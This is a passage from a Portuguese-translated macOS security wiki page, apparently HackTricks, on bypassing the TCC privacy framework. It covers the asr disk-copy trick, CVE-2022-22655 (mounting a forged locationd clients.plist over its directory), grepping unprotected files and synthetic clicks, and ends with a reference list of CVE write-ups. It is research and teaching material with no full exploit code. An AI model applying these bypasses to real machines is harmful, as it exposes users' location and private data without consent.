A ferramenta **`/usr/sbin/asr`** permitia copiar o disco inteiro e montá-lo em outro local, contornando as proteções do TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Serviços de localização

Os Serviços de Localização **não** são armazenados em um banco de dados TCC como os outros serviços. Eles são gerenciados por `locationd`, que mantém sua própria lista de permissões em **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Cada entrada é identificada pelo cliente (ID do pacote ou caminho do executável) e contém campos como `Authorized`, `BundleId`, `Executable` e `Registered`.<sup>[[4]](#references)</sup>

O próprio arquivo `clients.plist` é protegido pelo Sandbox/TCC e não pode ser editado nem mesmo como root — mas o diretório **`/var/db/locationd/` não era protegido contra montagem**. Assim, um invasor executando como root poderia criar uma imagem de disco contendo seu próprio `clients.plist` (com seu binário marcado como `Authorized`), montá-la sobre o diretório e reiniciar `locationd` para que a lista de permissões falsificada entrasse em vigor.<sup>[[3]](#references)</sup>

> [!TIP]
> Este é o mesmo padrão dos bypasses de TCC com `hdiutil`/`mount` mencionados acima: o *arquivo* é protegido, mas o *diretório onde ele está* não, então você substitui o diretório inteiro em vez do arquivo.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Por meio de apps de inicialização


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Por meio do grep

Em várias ocasiões, os arquivos armazenam informações confidenciais, como e-mails, números de telefone, mensagens... em locais desprotegidos (o que é considerado uma vulnerabilidade pela Apple).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Cliques sintéticos

Isso não funciona mais, mas [**funcionava antigamente**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Outra maneira usando [**eventos do CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [CVE-2020–9934: Contornando a estrutura de Transparência, Consentimento e Controle (TCC) do macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Contornando as proteções de privacidade do usuário do TCC do macOS por acidente e por projeto](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Bypass dos Serviços de Localização do TCC (relatório original)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Onde está Carmen Sandiego: abusando dos Serviços de Localização no macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: bypass do TCC rouba dados do iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (variáveis de ambiente SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Permitir o direito de usar variáveis de ambiente DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Notarização: o runtime reforçado](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Bypass de TCC de dia zero descoberto no malware XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "O que acontece no seu Mac fica no iCloud da Apple?!" - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Nova vulnerabilidade do macOS, "powerdir", pode permitir acesso não autorizado aos dados do usuário](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Alterar o diretório pessoal e contornar o TCC, também conhecido como CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Tocar música e contornar o TCC, também conhecido como CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Como roubar uma raposa (Firefox)](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 — Contornar o TCC com o Telegram no macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji — Revelando vulnerabilidades da Apple: auditoria de diskarbitrationd e storagekitd, parte 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle — Objective by the Sea v2.0: cliques sintéticos e interceptadores de eventos do CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking — prova de conceito](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow — Definir variáveis de ambiente no OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit — CVE-2020-9771: contorno do TCC e escalonamento de privilégios por meio de mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit — CVE-2021-30808: contorno do TCC montando sobre o banco de dados do TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Mais de 20 maneiras de contornar os mecanismos de privacidade do macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Vitória arrasadora contra o TCC — mais de 20 novas maneiras de contornar os mecanismos de privacidade do macOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Do Spotlight à Apple Intelligence — explorando uma vulnerabilidade zero-day para roubar os dados que alimentam a IA do macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
